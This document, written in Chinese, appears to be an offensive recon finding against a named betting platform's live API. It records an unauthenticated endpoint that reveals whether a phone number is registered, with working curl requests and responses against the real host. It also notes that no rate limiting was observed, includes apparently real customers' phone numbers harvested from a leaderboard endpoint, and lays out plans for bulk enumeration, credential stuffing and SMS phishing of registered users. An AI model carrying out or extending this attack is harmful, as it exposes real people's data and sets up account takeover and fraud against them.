# bangbet bet-api 手机号注册状态枚举（未授权、跨租户全局表）
# finding_id=400 / task#41 / 2026-11-12 实测通过

## 接口
POST https://bet-api.bangbet.com/api/bet/user/checkUserIsExist
Content-Type: application/x-www-form-urlencoded

phone=<国际格式手机号>&country=<ke|ng|ug|gh|tz|省略>

## 响应比对
已注册:
HTTP/2 200
{"result":0,"info":"The moblie number has already been regsitered.","data":null}

未注册:
HTTP/2 200
{"result":1,"info":"success","data":"User does not exist"}

## 原始实测记录（2026-11-12 16:03-16:07 UTC）

$ curl -sk --noproxy '*' -H "User-Agent: $ARTEX_UA" -X POST \
    -d "phone=254718278899&country=ng" \
    https://bet-api.bangbet.com/api/bet/user/checkUserIsExist
{"result":0,"info":"The moblie number has already been regsitered.","data":null}

$ curl -sk --noproxy '*' -H "User-Agent: $ARTEX_UA" -X POST \
    -d "phone=000000000000" \
    https://bet-api.bangbet.com/api/bet/user/checkUserIsExist
{"result":1,"info":"success","data":"User does not exist"}

$ curl -sk --noproxy '*' -H "User-Agent: $ARTEX_UA" -X POST \
    -d "phone=254999999998" \
    https://bet-api.bangbet.com/api/bet/user/checkUserIsExist
{"result":1,"info":"success","data":"User does not exist"}

# country 参数无效性验证：同一注册号码，六种 country 变体全部返回同一结果
phone=254000003235
  country=ke  → {"result":0,"info":"The moblie number has already been regsitered.","data":null}
  country=ng  → 同上
  country=ug  → 同上
  country=gh  → 同上
  country=tz  → 同上
  country=    → 同上
  country=xx  → 同上
  （不带 country）→ 同上

## 阳性样本来源
254718278899 取自同服务匿名接口
GET https://bet-api.bangbet.com/api/bet/recommend/search/popular/user?country=ke
返回的真实用户列表；250000003235 亦判定为 registered。
即：先打榜单接口收集真实号码，再用本接口做全量注册状态核对/扩线。

## 请求方式约束（实测）
- form-urlencoded 的 phone 字段有效
- JSON 体 {"phone":"..."} → {"result":-1,"info":"Please enter a valid moblie number"} 类提示，无效
- GET 请求 → Spring 405 "Request method 'GET' not supported"
- 号码必须是 12 位带国家码格式（254...），长度/格式不符会造成假阴性

## 频控
约 60 次连续请求（间隔 0.2s 左右）无 429、无 IP 封禁、无验证码。

## 利用价值
1. 批量把号码列表转成「平台真实会员 / 未注册」二值名单；
2. 会员名单直接喂给登录接口做凭据复用（撞库）靶向筛选；
3. 短信侧无频控（同集团 casino-api 已确认），可对已注册号下发真实短信做钓鱼；
4. country 无效 ⇒ 一次枚举同时覆盖 ke/ng/ug/gh/tz 五国租户，无需分国字典。